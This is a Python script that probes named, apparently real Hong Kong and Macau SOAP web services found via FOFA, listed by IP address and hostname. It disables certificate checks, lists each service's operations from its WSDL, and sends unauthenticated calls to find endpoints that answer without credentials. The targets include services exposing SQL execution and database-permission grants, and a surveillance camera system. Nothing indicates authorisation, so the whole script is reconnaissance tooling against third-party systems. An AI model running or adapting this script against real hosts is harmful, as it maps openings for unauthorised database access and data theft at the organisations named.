#!/usr/bin/env python3
"""Probe high-value HK/MO targets discovered by FOFA."""
import urllib.request, re, ssl, json

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

def soap_call(url, soap_action, body, timeout=15):
    req = urllib.request.Request(url, data=body.encode(),
        headers={'Content-Type': 'text/xml; charset=utf-8',
                 'SOAPAction': f'"{soap_action}"'})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode('utf-8', 'ignore')
    except Exception as e:
        return None, str(e)

def http_get(url, timeout=10):
    try:
        r = urllib.request.urlopen(url, timeout=timeout)
        return r.status, r.read().decode('utf-8', 'ignore')[:3000]
    except Exception as e:
        return None, str(e)[:200]

def probe(target, url, operations):
    print(f"\n{'='*60}")
    print(f"TARGET: {target}")
    print(f"URL: {url}")
    print(f"{'='*60}")

    # 1. Check WSDL
    wsdl_url = f"{url}?wsdl"
    status, wsdl = http_get(wsdl_url)
    if wsdl and len(wsdl) > 100:
        ops = re.findall(r'<wsdl:operation name="([^"]+)"', wsdl)
        unique_ops = list(set(ops))
        print(f"WSDL operations: {unique_ops[:30]}")

    # 2. Try no-auth operations first
    no_auth_tests = {
        "HelloWorld": "",
        "TestConnect": "",
        "TestSendData": "",
        "Test": "",
        "Now": "",
        "GetConfig": "",
        "Ping": "",
    }

    for op, inner in no_auth_tests.items():
        if op.lower() in [o.lower() for o in (operations or [])]:
            body = f"""<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <{op} xmlns="http://tempuri.org/" />
  </soap:Body>
</soap:Envelope>"""
            status, resp = soap_call(url, f"http://tempuri.org/{op}", body)
            if status == 200:
                print(f"  {op}: 200 OK -> {resp[:300]}")
            elif status:
                print(f"  {op}: HTTP {status}")
            else:
                if '500' in str(resp):
                    print(f"  {op}: HTTP 500")
                else:
                    print(f"  {op}: {resp[:100]}")

# ============================================================
# Probe all high-value targets
# ============================================================

# 1. ERP WebService HK
probe("ERP WebService HK",
      "http://47.243.107.130:8090/Service1.asmx",
      [])

# 2. KSK HK SQL Service
probe("KSK HK SQL Service",
      "http://mail.kskhk.com:88/Service1.asmx",
      ["ExecuteSql", "ExecuteSqlForImg", "ExecuteSqlTran", "Exists", "GetMaxBillCode", "GetMaxID", "GetMaxLineID", "GetSingle", "HelloWorld", "Query", "GetStockCompute"])

# 3. Surveillance system
probe("Surveillance System",
      "http://47.76.157.238:8080/Service1.asmx",
      ["SaveCameraData", "SaveNumCrowdData", "TestConnect", "TestSendData"])

# 4. Horse racing service
probe("Horse Racing Service",
      "http://114.199.76.51:8080/Service1.asmx",
      ["GetConfig", "GetContent", "GetLastHour", "GetRace", "GetRaceByRaceIndex", "Now"])

# 5. 202.70.172.83:8090 HK
probe("HK 202.70.172.83:8090",
      "http://202.70.172.83:8090/Service1.asmx",
      [])

# 6. Second SQL service with different ops
probe("SQL Service 115.160.166.18:9999",
      "http://115.160.166.18:9999/Service1.asmx",
      ["ExecuteSQL", "ExecuteSQLSync", "ExecuteSQL_DW", "GetDataWithArgs", "GetDataWithArgs_DW", "GrantDBPermission", "HelloWorld"])

print("\n\nDone.")
